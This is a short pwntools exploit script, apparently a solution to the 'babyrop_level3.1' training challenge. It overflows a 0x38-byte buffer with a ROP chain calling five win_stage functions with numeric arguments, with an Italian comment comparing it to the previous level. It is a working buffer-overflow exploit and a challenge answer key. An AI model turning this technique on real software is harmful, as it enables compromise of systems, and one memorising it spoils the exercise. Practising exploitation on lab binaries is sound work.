from pwn import *
context.arch='amd64'
elf = ELF("/challenge/babyrop_level3.1")

io = elf.process()

#dal 2 cambia solo che ho 5 stage funcs e devo passare un argomento che corrisponde al num dello stage
rop = ROP(elf) 
rop.win_stage_1(1)
rop.win_stage_2(2)
rop.win_stage_3(3)
rop.win_stage_4(4)
rop.win_stage_5(5)

buff_addr = 0x38

PAYLOAD = b'A'*buff_addr + rop.chain()

io.sendline(PAYLOAD)

io.interactive()